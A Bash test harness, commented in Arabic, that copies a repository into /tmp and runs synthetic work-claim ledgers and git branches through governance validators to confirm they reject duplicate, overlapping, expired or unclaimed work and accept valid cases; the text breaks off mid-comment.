#!/usr/bin/env bash
# test-governance.sh — إثبات أن آلية منع التكرار تعمل فعلاً، لا وصفاً.
# ينسخ المستودع إلى /tmp، يُنشئ git حقيقياً، ويجرّب حالات الفشل والنجاح المتوقعة.
# لا يلمس المستودع الأصلي. يُشغَّل يدوياً وفي وظيفة governance-guard.
#
#   bash scripts/checks/test-governance.sh
#
# ── لماذا أُعيدت كتابة هذه الحزمة (M0-12) ────────────────────────────────
# كانت الحزمةُ تُشوِّه **صفّاً بعينِه بالاسم** (`CLM-0001`) وتعمل على **فرعٍ بعينِه**
# (`chore/unified-roadmap-governance`)، وكلاهما انتقلَ إلى قسم «المحرَّرة» عند دمج MR !81.
# فصارت أربعُ حالاتٍ تكذب:
#   • ثلاثُ سلبيّاتٍ (حجزان لنفس العنصر · عنصرٌ غير موجود · حجزٌ بلا مالك) تُشوِّه صفّاً
#     في جدولِ «المحرَّرة» ذي الستّةِ أعمدة، والمدقِّقُ يُسقِط أيَّ صفٍّ `NF < 9` قبل النظر
#     فيه — فكانت تُدقّق سطراً ميتاً وتأتي `pass` بدل `fail`.
#   • حالةُ حارسِ SIGPIPE تُشغَّل على فرعٍ بلا حجزٍ نشط، فتفشل بـ«لا حجز نشط للفرع»
#     **قبل أن تصل إلى ما تحرسه** — أي أنّ حارسَ انحدارِ M0-11 لم يكن يحرس شيئاً.
#   • وحالتا المهلةِ كانتا تُصادفان صفّاً حيّاً بترتيبِ الصفوف لا بتصميم.
# العلاج: الحزمةُ **تبني سجلَّ حجزٍ صناعيّاً كاملاً** في نسخةِ /tmp لكلِّ حالة، ولا تقرأ
# ولا تُشوِّه أيَّ صفٍّ حقيقي. ومعرِّفاتُ عناصرِ العملِ تُقرأ من اللوحةِ وقتَ التشغيل،
# والتواريخُ تُحسب من تاريخِ اليوم — فلا تتلف الحزمةُ بمرورِ الوقتِ ولا بتحريرِ حجز.
#
# المرجع: docs/00-rules/WORK_CLAIM_RULE.md · اللوحة: M0-11 (SIGPIPE) · M0-12 (هذه)
set -uo pipefail

REPO_ROOT="$(cd "$(dirname "$0")/../.." && pwd)"

T=/tmp/gov_proof
rm -rf "$T"; mkdir -p "$T"
cp -r "$REPO_ROOT/." "$T/" 2>/dev/null
cd "$T" || exit 1
rm -rf .git

git init -q -b main
git config user.email t@t.t; git config user.name t
git add -A >/dev/null 2>&1
git commit -qm "baseline" >/dev/null 2>&1
git update-ref refs/remotes/origin/main HEAD
git branch -f origin-main >/dev/null 2>&1
# CLM-0445: capture the clean proof-repo HEAD after the initial commit so the
# final "valid full state" positive case can reset to it. Earlier test cases
# create files inside /tmp/gov_proof (test repos, fixtures, mutated ledgers);
# `git add -A` in the final case would stage those leftovers and change the
# live static counts (packages, test_files_tracked) vs BASELINE.json —
# causing check 11 to fail spuriously. The reset guarantees the final case
# starts from the same clean tree the baseline was generated from.
PROOF_BASE_HEAD="$(git rev-parse HEAD)"
# RISK-0028 gate 4(b) requires `repo.commit` in BASELINE.json to resolve. This
# synthetic repository has a fresh history, so the recorded commit is imported
# from the real repository (object only, under a private ref). The gate is not
# relaxed: if the real checkout lacks the commit, the git-context case fails.
_BASE_COMMIT="$(python3 -c "import json;print((json.load(open('docs/12-testing/BASELINE.json')).get('repo') or {}).get('commit',''))" 2>/dev/null)"
# CLM-0538: after a squash merge the recorded commit is absent from the real
# checkout too; retrieve it there by SHA with the same helper the gate uses,
# so the proof repo imports the same object the gate would resolve.
if [[ -n "$_BASE_COMMIT" ]]; then
  python3 "$REPO_ROOT/scripts/checks/lib/baseline_commit.py" "$REPO_ROOT" "$_BASE_COMMIT" >/dev/null 2>&1 || true
  git fetch -q "$REPO_ROOT" "$_BASE_COMMIT:refs/baseline/recorded" >/dev/null 2>&1 \
    || printf '  (repo.commit %s not importable from the real checkout — the git-context case will report it)\n' "${_BASE_COMMIT:0:12}"
fi

PASS=0; FAIL=0
t() { # t <وصف> <متوقع: pass|fail> <أمر...>
  local desc="$1" expect="$2"; shift 2
  local out rc
  out="$("$@" 2>&1)"; rc=$?
  local got=pass; (( rc != 0 )) && got=fail
  if [[ "$got" == "$expect" ]]; then
    printf '  \033[32m✓\033[0m %-58s (كما هو متوقع: %s)\n' "$desc" "$expect"; ((PASS++))
  else
    printf '  \033[31m✗\033[0m %-58s متوقع %s وجاء %s\n' "$desc" "$expect" "$got"
    printf '%s\n' "$out" | sed 's/^/      /' | tail -12
    ((FAIL++))
  fi
}

CL=docs/16-progress/WORK_CLAIMS.md
BOARD=docs/16-progress/LAUNCH_EXECUTION_BOARD.md

# ── معطياتٌ تُقرأ وقتَ التشغيل، فلا يُثبَّت في الحزمة معرِّفٌ ولا تاريخ ─────────
mapfile -t ITEMS < <(grep -oE '^\| *M[0-9]+-[0-9A-Za-z]+ *\|' "$BOARD" | tr -d '| ' | head -2)
ITEM_A="${ITEMS[0]:-}"; ITEM_B="${ITEMS[1]:-}"
if [[ -z "$ITEM_A" || -z "$ITEM_B" ]]; then
  printf '\033[31m✗ تعذّر قراءة معرّفَي عنصرِ عملٍ من اللوحة — الحزمة لا تستطيع بناء سجلٍّ صالحاً.\033[0m\n'
  exit 1
fi
TODAY="$(date -u +%Y-%m-%d)"
D_OK="$(date -u -d "$TODAY +10 days" +%Y-%m-%d)"    # مهلةٌ صالحة
D_LONG="$(date -u -d "$TODAY +120 days" +%Y-%m-%d)" # تتجاوز 14 يوماً
D_PAST_S="$(date -u -d "$TODAY -40 days" +%Y-%m-%d)"
D_PAST_E="$(date -u -d "$TODAY -30 days" +%Y-%m-%d)" # منتهية

# ledger <صفوف نشطة على stdin> — يبني سجلَّ حجزٍ صناعيّاً كاملاً يقرؤه المدقِّق.
# الصفُّ المحرَّرُ في القسم 3 مقصودٌ: يُثبت أنّ صفوفَ «المحرَّرة» تُهمَل ولا تُحتسب.
ledger() {
  local rows; rows="$(cat)"
  {
    printf '# سجل حجز العمل (Work Claims) — سجلٌّ صناعيٌّ لاختبار الحوكمة\n\n'
    printf '## 2. الحجوزات النشطة\n\n'
    printf '| Claim ID | Work Item | Owner | Branch | Scope Paths | Started | Expires | Status |\n'
    printf '| --- | --- | --- | --- | --- | --- | --- | --- |\n'
    printf '%s\n' "$rows"
    printf '\n## 3. الحجوزات المحرَّرة (Released)\n\n'
    printf '| Claim ID | Work Item | Owner | Branch | Released | سبب التحرير |\n'
    printf '| --- | --- | --- | --- | --- | --- |\n'
    printf '| CLM-7000 | %s | @gamma | test/released | %s | دُمج — يجب أن يُهمَل هذا الصف تماماً |\n' "$ITEM_A" "$TODAY"
  } > "$CL"
}
row() { # row <cid> <item> <owner> <branch> <scope> [started] [expires]
  printf '| %s | %s | %s | %s | %s | %s | %s | Active |\n' \
    "$1" "$2" "$3" "$4" "$5" "${6:-$TODAY}" "${7:-$D_OK}"
}

printf '\n\033[1m═══ إثبات آلية منع تكرار العمل ═══\033[0m\n'
printf '\033[2m  عناصر العمل المقروءة من اللوحة: %s · %s   |   اليوم: %s\033[0m\n\n' "$ITEM_A" "$ITEM_B" "$TODAY"

printf '\033[1m[أ] سلامة السجل الحقيقي\033[0m\n'
t "السجل الحقيقي في المستودع سليم" pass bash scripts/checks/validate-work-claims.sh

printf '\n\033[1m[ب] سلامة السجل — على سجلٍّ صناعيٍّ لا يعتمد على صفٍّ حقيقي\033[0m\n'

# مرجعٌ موجب: السجلُّ الصناعيُّ الأساسُ يجب أن يكون سليماً، وإلّا فكلُّ سلبيّةٍ بعده كاذبة.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/,scripts/")
$(row CLM-8002 "$ITEM_B" @beta test/beta "services/beta/")
ROWS
t "السجل الصناعي الأساس سليم (مرجع موجب)" pass bash scripts/checks/validate-work-claims.sh

# حالة 1: حجزان لنفس عنصر العمل — صفّان نشطان، مالكان مختلفان
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
$(row CLM-8002 "$ITEM_A" @beta test/beta "services/beta/")
ROWS
t "يرفض حجزين لنفس عنصر العمل" fail bash scripts/checks/validate-work-claims.sh

# حالة 2: تقاطع نطاقات بين مالكين مختلفين (أحد المسارين يحتوي الآخر)
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
$(row CLM-8002 "$ITEM_B" @beta test/beta "services/alpha/nested/")
ROWS
t "يرفض تقاطع نطاق بين مالكين مختلفين" fail bash scripts/checks/validate-work-claims.sh

# حالة 3: نطاق منفصل تماماً = مسموح (لا منع زائد)
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
$(row CLM-8002 "$ITEM_B" @beta test/beta "services/beta/")
ROWS
t "يسمح بنطاق منفصل تماماً (لا منع زائد)" pass bash scripts/checks/validate-work-claims.sh

# حالة 4: تقاطعٌ على سجلٍّ مشترك = مسموح (القاعدة تُلزم الجميعَ بتحديثه)
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/,docs/16-progress/TASK_LOG.md")
$(row CLM-8002 "$ITEM_B" @beta test/beta "services/beta/,docs/16-progress/TASK_LOG.md")
ROWS
t "يسمح بتقاطع على سجلٍّ مشترك مستثنى" pass bash scripts/checks/validate-work-claims.sh

# حالة 5: نفس المالك على نفس المسار = مسؤوليته لا تقاطع
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
$(row CLM-8002 "$ITEM_B" @alpha test/beta "services/alpha/")
ROWS
t "يسمح بتقاطع نطاق لنفس المالك" pass bash scripts/checks/validate-work-claims.sh

# حالتا M0-13: الوكيلُ وصاحبُه **جهةٌ واحدة**، ومالكانِ مختلفانِ **جهتان**.
# الحالتانِ متلازمتانِ بقصد: الأولى وحدَها تُرضيها دالةٌ تُرجِع صفراً دائماً
# — أي تعطيلٌ كاملٌ لفحصِ التقاطعِ في ثوبِ تطبيع. والثانيةُ هي التي تمنع ذلك.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" "@alpha" test/alpha "services/alpha/")
$(row CLM-8002 "$ITEM_B" "@alpha (agent:computer)" test/beta "services/alpha/")
ROWS
t "يسمح بتقاطع الوكيل مع صاحبِه (جهة واحدة)" pass bash scripts/checks/validate-work-claims.sh

# وكيلانِ لصاحبَينِ مختلفَين: جهتانِ وإن تشابهت اللاحقةُ — يُرفض.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" "@alpha (agent:computer)" test/alpha "services/alpha/")
$(row CLM-8002 "$ITEM_B" "@beta (agent:computer)" test/beta "services/alpha/nested/")
ROWS
t "يرفض تقاطع وكيلَينِ لصاحبَينِ مختلفَين" fail bash scripts/checks/validate-work-claims.sh

# حالتا M0-20: فحصُ الحجزِ المزدوجِ يقرأ **الجهةَ** لا العنصرَ وحدَه.
# عيبٌ وقع فعلاً رصدَته دفعةُ M1-02: كان الفحصُ يرفض أيَّ عنصرَينِ متطابقَينِ بلا
# نظرٍ للمالكِ، فيمنعُ جهةً واحدةً من حملِ عنصرِ العملِ نفسِه على فرعَينِ مُكدَّسَين
# (وكيلٌ وصاحبُه، أو نفسُ البشريِّ على أكثرَ من فرعٍ متتالٍ) — وهو عملٌ مشروعٌ.
# الحالتانِ متلازمتانِ بقصدٍ (كما في M0-13):
#   • الموجبةُ (نفسُ العنصرِ + نفسُ الجهةِ + فرعانِ) تُرضيها عودةُ الفحصِ إلى رفضِ
#     العنصرِ وحدَه — فتسقطُ وحدَها عندَ إرجاعِ الإصلاح.
#   • السلبيّةُ (نفسُ العنصرِ + جهتُانِ مختلفتُانِ) تُرضيها تعطيلُ الفحصِ كلِّه —
#     فتسقطُ وحدَها عندَ حذفِ كتلةِ الرفض.
# فلا تستُر إحداهما سقوطَ الأخرى.

# الموجبةُ: نفسُ العنصرِ + نفسُ الجهةِ (بعدَ التطبيعِ) + فرعانِ مُكدَّسانِ → قبول.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" "@alpha" test/alpha "services/alpha/")
$(row CLM-8002 "$ITEM_A" "@alpha (agent:computer)" test/beta "services/alpha/")
ROWS
t "يسمح بنفس العنصر لنفس الجهة على فرعين مُكدَّسين" pass bash scripts/checks/validate-work-claims.sh

# السلبيّةُ: نفسُ العنصرِ + جهتُانِ مختلفتُانِ + نطاقانِ **غيرُ متداخلَين** → رفضٌ حصريّاً
# من فحصِ الحجزِ المزدوجِ (لا من فحصِ التقاطعِ، إذ لا تداخلَ)، فتسقطُ وحدَها عندَ
# تعطيلِ فحصِ الحجزِ المزدوجِ وحدَه.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" "@alpha" test/alpha "services/alpha/")
$(row CLM-8002 "$ITEM_A" "@beta" test/beta "services/beta/")
ROWS
t "يرفض نفس العنصر لجهتين مختلفتين" fail bash scripts/checks/validate-work-claims.sh

# حالة 6: حجز منتهي المهلة
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/" "$D_PAST_S" "$D_PAST_E")
ROWS
t "يرفض حجزاً منتهي المهلة" fail bash scripts/checks/validate-work-claims.sh

# حالة 7: مهلة تتجاوز 14 يوماً
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/" "$TODAY" "$D_LONG")
ROWS
t "يرفض مهلة تتجاوز 14 يوماً" fail bash scripts/checks/validate-work-claims.sh

# حالة 8: عنصر عمل غير موجود في اللوحة
ledger <<ROWS
$(row CLM-8001 M9-99 @alpha test/alpha "services/alpha/")
ROWS
t "يرفض عنصر عمل غير موجود في اللوحة" fail bash scripts/checks/validate-work-claims.sh

# حالة 9: مالك فارغ
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" "—" test/alpha "services/alpha/")
ROWS
t "يرفض حجزاً بلا مالك" fail bash scripts/checks/validate-work-claims.sh

# حالة 10: مالك بلا @
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" alpha test/alpha "services/alpha/")
ROWS
t "يرفض مالكاً لا يبدأ بـ@" fail bash scripts/checks/validate-work-claims.sh

# حالة 11: نطاق فارغ
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "—")
ROWS
t "يرفض حجزاً بنطاق فارغ" fail bash scripts/checks/validate-work-claims.sh

# حالة 12: صيغة الوكيل '@handle (agent:<name>)' مقبولة
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" "@alpha (agent:computer)" test/alpha "services/alpha/")
ROWS
t "يقبل مالكاً بصيغة الوكيل @handle (agent:x)" pass bash scripts/checks/validate-work-claims.sh

# حالة 13: حارسُ العطبِ الذي أنتج M0-12 — صفوفُ «المحرَّرة» يجب أن تُهمَل تماماً.
# لو عادَ المدقِّقُ يقرأ الصفوفَ الناقصةَ الأعمدةِ لَصار CLM-7000 حجزاً ثانياً لـITEM_A
# ولانقلبت هذه الحالةُ إلى fail — وهو بالضبط ما يجب أن تكشفه.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
ROWS
t "يهمل صفوف «المحرَّرة» ولا يحتسبها حجزاً (حارس M0-12)" pass bash scripts/checks/validate-work-claims.sh

# ── حالة 14: السجلُّ لا يُناقِضُ نفسَه (M0-38) ────────────────────────────
# **العطبُ المقيسُ:** بقيَ `CLM-0078` صفّاً `Active` وفوقَهُ سطرُ إفراجٍ مُوثَّقٌ
# بالقياسِ منذُ 2026-09-05 — والحارسُ لا يقرأُ سطورَ الإفراجِ إطلاقاً فعمِيَ عن
# التناقضِ بنيويّاً، فأُقفِلَ نطاقٌ على فرعٍ محذوفٍ وصارَ في السجلِّ عطبٌ موقوتٌ
# ينفجرُ عندَ انقضاءِ المهلةِ. والحالاتُ أدناهُ تقيسُ الاتّجاهَينِ **وحدَّ الدقّةِ**.
note() { printf '\n> %s\n' "$1" >> "$CL"; }  # سطرُ ملاحظةٍ يُلحَقُ بالسجلِّ الصناعيِّ

ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
ROWS
note "**\`CLM-8001\` حُرِّر (2026-09-05) — دُمج عبر PR #34 · \`ahead_by: 0\`.**"
t "حجزٌ نشطٌ ولهُ سطرُ إفراجٍ («المُعرِّفُ ثمَّ الفعلُ») يُسقِط (M0-38)" fail bash scripts/checks/validate-work-claims.sh

ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
ROWS
note "**حُرِّرَ \`CLM-8001\`** وأُعيدَ الحجزُ بنطاقٍ أوسعَ."
t "الاتّجاهُ المعاكسُ («الفعلُ ثمَّ المُعرِّفُ») يُسقِط أيضاً" fail bash scripts/checks/validate-work-claims.sh

ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
ROWS
note "**\`CLM-8001\` حرر (بلا تشكيلٍ) — دُمج.**"
t "التشكيلُ لا يُفلِتُ الفعلَ — الفعلُ يُطبَّعُ قبلَ المطابقةِ" fail bash scripts/checks/validate-work-claims.sh

# حدُّ الدقّةِ: سطرُ إفراجِ **غيرِهِ** لا يُحسَبُ عليهِ (سابقةُ CLM-0148/CLM-0147).
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
ROWS
note "**\`CLM-8009\` — حُرِّرَ \`CLM-8008\` وأُعيدَ الحجزُ على الفرعِ نفسِه.**"
t "ذكرُ إفراجِ حجزٍ آخرَ لا يُسقِطُ الحجزَ النشطَ (لا منعَ زائدٌ)" pass bash scripts/checks/validate-work-claims.sh

# وذكرُ المُعرِّفِ في سياقٍ ليسَ إفراجاً لا يُسقِطُ: الاقترانُ مباشرٌ لا مجاورةٌ.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
ROWS
note "**\`CLM-8001\` — وُسِّعَ نطاقُهُ بقرارِ مالكِ البرنامجِ، ولم يُحرَّرْ بعدُ أيُّ حجزٍ في هذه الدفعةِ.**"
t "ذكرُ المُعرِّفِ بلا اقترانٍ مباشرٍ بفعلِ التحريرِ يمرُّ" pass bash scripts/checks/validate-work-claims.sh

# ── حالة 15: قارئٌ واحدٌ للسجلِّ — والمدقِّقانِ لا يفترقانِ (M0-38) ─────────
# **العطبُ المقيسُ:** كانَ `validate-claim-freshness.sh` يقرأُ الحالةَ **احتواءً**
# (`$9 ~ /Active/`) و`validate-work-claims.sh` **مطابقةً تامّةً** — ورأسُ الأوّلِ
# يشهدُ بأنّهما سواءٌ. فصفٌّ **محرَّرٌ** دليلُ تحريرِهِ يذكرُ كلمةَ حالتِهِ السابقةِ
# («وعمودُ الحالةِ بقيَ `Active`») قرأهُ الأوّلُ محرَّراً والثاني **نشطاً**، فأسقطَ
# البوّابةَ على حجزٍ لا وجودَ لهُ — وهذا وقعَ فعلاً في دفعةِ `CLM-0166` نفسِها.
# فصارَ القارئُ واحداً في `lib/claims_rows.sh`، والحالتانِ تقيسانِ **اتّفاقَهما**.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
| CLM-8002 | $ITEM_B | @beta | test/beta-deleted | services/beta/ | $TODAY | $D_OK | Released (دُمجَ · وعمودُ الحالةِ كانَ \`Active\` قبلَ التسويةِ) |
ROWS
t "صفٌّ محرَّرٌ يذكرُ كلمةَ «Active» في دليلِهِ لا يُحتسَبُ حجزاً (حارسُ الحجوزاتِ)" pass bash scripts/checks/validate-work-claims.sh
t "والقارئُ نفسُهُ في حارسِ البياتِ: لا فرعَ يُسأَلُ عنهُ لصفٍّ محرَّرٍ" pass bash scripts/checks/validate-claim-freshness.sh "$CL"

# والاتّجاهُ الموجبُ يُقاسُ على القارئِ ذاتِهِ لا على الشبكةِ: صفٌّ نشطٌ **يُرى**،
# وصفٌّ محرَّرٌ يذكرُ كلمةَ الحالةِ في دليلِهِ **لا يُرى** — حكمٌ واحدٌ للحارسَينِ.
reader_sees_only_active() {
  ( source scripts/checks/lib/claims_rows.sh
    out="$(claims_active_rows "$CL")"
    grep -q 'CLM-8001' <<< "$out" || { echo "✗ القارئُ لم يرَ الحجزَ النشطَ"; exit 1; }
    grep -q 'CLM-8002' <<< "$out" && { echo "✗ القارئُ احتسبَ صفّاً محرَّراً حجزاً"; exit 1; }
    exit 0 )
}
t "القارئُ يرى النشطَ ولا يرى المحرَّرَ الذي يذكرُ كلمةَ «Active» في دليلِهِ" pass reader_sees_only_active

printf '\n\033[1m[ج] احتواء الملفات المُعدّلة داخل النطاق المحجوز (git حقيقي)\033[0m\n'

ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/,scripts/")
$(row CLM-8002 "$ITEM_B" @beta test/beta "services/beta/")
ROWS
cp "$CL" /tmp/CL.fixture
git add -A >/dev/null; git commit -qm "fixture ledger" >/dev/null
git checkout -q -b test/alpha

# ملف داخل النطاق المحجوز
mkdir -p services/alpha/src && echo "export const a = 1" > services/alpha/src/index.ts
git add -A >/dev/null; git commit -qm "in scope" >/dev/null
t "يسمح بتعديل داخل النطاق المحجوز" pass bash scripts/checks/validate-work-claims.sh origin/main HEAD

# ── R14-04: فرعٌ متأخّرٌ عن main لا يُحاسَبُ على ما دخلَ main بعدَ تفرّعِه ──
# العطبُ الذي وقعَ في market#148: الفحصُ يقارنُ بـ`git diff OLD NEW` (نقطتان)، فيحسبُ
# ما تغيّرَ في main بعدَ الشوكةِ كأنّه من الطلبِ، ويرفضُ فرعاً كلُّ ملفّاتِه داخلَ حجزه.
# الحالاتُ الثلاثُ متكاملة: المتأخّرُ داخلَ الحجزِ يمرّ، والمتأخّرُ خارجَه يفشلُ (حدٌّ لا
# إلغاء)، والمحدَّثُ (الحالتانِ التاليتانِ بعدَ إعادةِ origin/main) سلوكُه كما كان.
MAIN_BEFORE_STALE="$(git rev-parse origin/main)"
git checkout -q --detach origin/main
mkdir -p services/omega-main/src && echo "export const m = 1" > services/omega-main/src/main-only.ts
git add -A >/dev/null; git commit -qm "main advances after fork (R14-04 fixture)" >/dev/null
git update-ref refs/remotes/origin/main HEAD
git checkout -q test/alpha
t "فرع متأخّر عن main لم يعدّل إلا ما في حجزه: يمرّ (R14-04)" pass bash scripts/checks/validate-work-claims.sh origin/main HEAD

mkdir -p services/beta/src && echo "export const b2 = 1" > services/beta/src/stale-out.ts
git add -A >/dev/null; git commit -qm "out of scope on a stale branch (R14-04 fixture)" >/dev/null
t "فرع متأخّر عن main عدّل ملفاً خارج حجزه: يفشل (R14-04)" fail bash scripts/checks/validate-work-claims.sh origin/main HEAD
git reset -q --hard HEAD~1
git update-ref refs/remotes/origin/main "$MAIN_BEFORE_STALE"

# ملف خارج النطاق المحجوز — فرعٌ محدَّث (origin/main عند قاعدة الشوكة): السلوكُ كما كان
mkdir -p services/beta/src && echo "export const b = 1" > services/beta/src/index.ts
git add -A >/dev/null; git commit -qm "out of scope" >/dev/null
t "يرفض تعديل ملف خارج النطاق المحجوز" fail bash scripts/checks/validate-work-claims.sh origin/main HEAD
git reset -q --hard HEAD~1

# ── حالتا M0-19: حجزانِ نشطانِ على الفرعِ الواحدِ يُقرآنِ معاً لا أوّلُهما ──
#
# العيبُ الذي أنتج هذا العنصرَ: كان الحارسُ يقف عندَ أوّلِ حجزٍ يطابق الفرعَ، فيرفض
# ملفّاً يُغطّيه حجزٌ ثانٍ نشطٌ على الفرعِ نفسِه — وهو الحلُّ الذي تأمر به §6 وتطبعه
# رسالةُ رفضِه هو. والحالتانِ متلازمتانِ بقصد: الأولى وحدَها يُرضيها اتّحادٌ يقبل كلَّ
# شيءٍ، والثانيةُ تُثبت أنّ الاتّحادَ **حدٌّ لا إلغاءٌ للحدّ** — ما خرج عن الحجزَينِ معاً
# يبقى مرفوضاً.
ledger <<ROWS
$(row CLM-8001 "$ITEM_A" @alpha test/alpha "services/alpha/")
$(row CLM-8003 "$ITEM_B" @alpha test/alpha "services/delta/")
ROWS
mkdir -p services/alpha/src services/delta/src
echo "export const a = 2" > services/alpha/src/index.ts
echo "export const d = 1" > services/delta/src/index.ts
git add -A >/dev/null; git commit -qm "two claims one branch" >/dev/null
t "يقبل ملفَّينِ يغطّيهما حجزانِ نشطانِ على الفرعِ نفسِه (M0-19)" pass bash scripts/checks/validate-work-claims.sh origin/main HEAD

mkdir -p services/epsilon/src && echo "export const e = 1" > services/epsilon/src/index.ts
git add -A >/dev/null; git commit -qm "outside the union" >/dev/null
t "يرفض ملفّاً خارجَ اتّحادِ الحجزَينِ معاً (M0-19)" fail bash scripts/checks/validate-work-claims.sh origin/main HEAD
git reset -q --hard HEAD~2
cp /tmp/CL.fixture "$CL"
git add -A >/dev/null; git commit -qm "restore ledger" >/dev/null

# السجلات المشتركة الخمسة: مسموحةٌ وإن لم تُذكر في النطاق
for f in TASK_LOG LAUNCH_EXECUTION_BOARD WORK_CLAIMS WORK_INDEX MASTER_PROGRESS; do
  [[ -f "docs/16-progress/$f.md" ]] && printf '\n<!-- حالة اختبار -->\n' >> "docs/16-progress/$f.md"
done
git add -A >/dev/null; git commit -qm "shared ledgers only" >/dev/null
t "يسمح بتعديل السجلات المشتركة الخمسة خارج النطاق" pass bash scripts/checks/validate-work-claims.sh origin/main HEAD
git reset -q --hard HEAD~1
cp /tmp/CL.fixture "$CL"

# فرع بلا حجز
git checkout -q -b test/unclaimed
mkdir -p services/gamma/src && echo "export const g = 1" > services/gamma/src/index.ts
git add -A >/dev/null; git commit -qm "no claim" >/dev/null
t "يرفض الدفع من فرع بلا حجز نشط" fail bash scripts/checks/validate-work-claims.sh origin/main HEAD
git reset -q --hard HEAD~1

git checkout -q test/alpha
git branch -qD test/unclaimed >/dev/null 2>&1

# حالتا M0-14: `docs/` داخلَ الحماية، والسجلاتُ الخمسةُ خارجَها.
#
# الحالتانِ متلازمتانِ بقصد: الأولى وحدَها يُرضيها توسيعٌ يشمل كلَّ شيءٍ —
# فيصير كلُّ توثيقٍ مستحيلاً بلا حجزٍ سابق، والقاعدةُ تُلزم **كلَّ** دافعٍ
# بتحديثِ السجلاتِ الخمسة. والثانيةُ هي التي تمنع ذلك.
#
# وكلتاهما تنشأانِ من `origin/main` لا من `test/alpha`: لو فُرِعتا من فرعٍ يحمل
# تعديلَ كودٍ لكان ذلك الكودُ في الفرقِ فيُوجِب حجزاً وحدَه — فتمرُّ الأولى
# وتفشل الثانيةُ لسببٍ من صنعِ الحزمةِ لا من عيبٍ في البوّابة، وهو عينُ ما عولِج في M0-12.
# والسجلُ هنا هو السجلُ الحقيقيُّ: لا حجزَ فيه لفروعِ الاختبار، وهو المطلوب.
git checkout -q -b test/unclaimed-docs origin/main
printf '\n<!-- حالة اختبار M0-14 -->\n' >> docs/00-rules/WORK_CLAIM_RULE.md
git add -A >/dev/null; git commit -qm "docs change, no claim" >/dev/null
t "يرفض تعديل وثيقة غير السجلات من فرع بلا حجز" fail bash scripts/checks/validate-work-claims.sh origin/main HEAD

git checkout -q -b test/unclaimed-ledgers origin/main
for f in TASK_LOG LAUNCH_EXECUTION_BOARD WORK_CLAIMS WORK_INDEX MASTER_PROGRESS; do
  [[ -f "docs/16-progress/$f.md" ]] && printf '\n<!-- حالة اختبار M0-14 -->\n' >> "docs/16-progress/$f.md"
done
git add -A >/dev/null; git commit -qm "shared ledgers only, no claim" >/dev/null
t "يسمح بالسجلات الخمسة من فرع بلا حجز" pass bash scripts/checks/validate-work-claims.sh origin/main HEAD

git checkout -q -f test/alpha
git branch -qD test/unclaimed-docs test/unclaimed-ledgers >/dev/null 2>&1
cp /tmp/CL.fixture "$CL"

printf '\n\033[1m[د] قاعدة التوثيق مع الدفع\033[0m\n'

# كودٌ بلا تحديثِ السجلِّ واللوحة — على فرعٍ **له حجزٌ نشط**، فالرفضُ يقع على قاعدةِ
# التوثيقِ وحدَها ولا يُشوَّش بغيابِ حجز.
mkdir -p services/alpha/src && echo "export const c = 1" > services/alpha/src/extra.ts
git add -A >/dev/null; git commit -qm "code without ledger" >/dev/null
t "يرفض كوداً بلا تحديث السجل واللوحة" fail bash scripts/checks/require-doc-update.sh origin/main HEAD
git reset -q --hard HEAD~1

# لمسُ السجلِّ بلا إدخالٍ يحمل Work Item(s) لا يكفي
echo "export const d = 1" > services/alpha/src/extra.ts
printf '\n<!-- لمسة بلا إدخال -->\n' >> docs/16-progress/TASK_LOG.md
printf '\n<!-- لمسة بلا إدخال -->\n' >> "$BOARD"
git add -A >/dev/null; git commit -qm "ledger touched without entry" >/dev/null
t "يرفض لمسَ السجل بلا إدخال يحمل Work Item(s)" fail bash scripts/checks/require-doc-update.sh origin/main HEAD
git reset -q --hard HEAD~1

# حارس انحدار M0-11: `grep -q` بعد أنبوب مع pipefail يتلقّى git إشارة SIGPIPE فيُرفض
# عملٌ صحيح. TASK_LOG يتجاوز 650 KB فالعيب يقع دائماً لا نادراً.
# يُنفَّذ على فرعٍ **له حجزٌ نشط ونطاقُه يشمل scripts/**، وإلّا فشلت الحالةُ لغيابِ
# الحجزِ قبل أن تصل إلى ما تحرسه — وهو ما كان يحدث قبل M0-12.
printf '\n### [2026-01-01] حالة اختبار\n\n- **Work Item(s):** %s\n- **Why:** حارس انحدار\n' "$ITEM_A" >> docs/16-progress/TASK_LOG.md
printf '\n<!-- حالة اختبار -->\n' >> "$BOARD"
echo '# حالة اختبار' >> scripts/checks/verify-governance.sh
git add -A >/dev/null; git commit -qm "valid entry with large diff" >/dev/null
t "يقبل إدخالاً صحيحاً مع diff كبير (حارس SIGPIPE)" pass bash scripts/checks/require-doc-update.sh origin/main HEAD

# ── M0-29: الصيغةُ تُقاسُ على الملفِّ كلِّه لا على الـdiff وحدَه ───────────
# العيبُ المقيسُ 2026-09-13: سبعةُ إدخالاتٍ كتبت `**Work Item(s):** ` بشفرةٍ
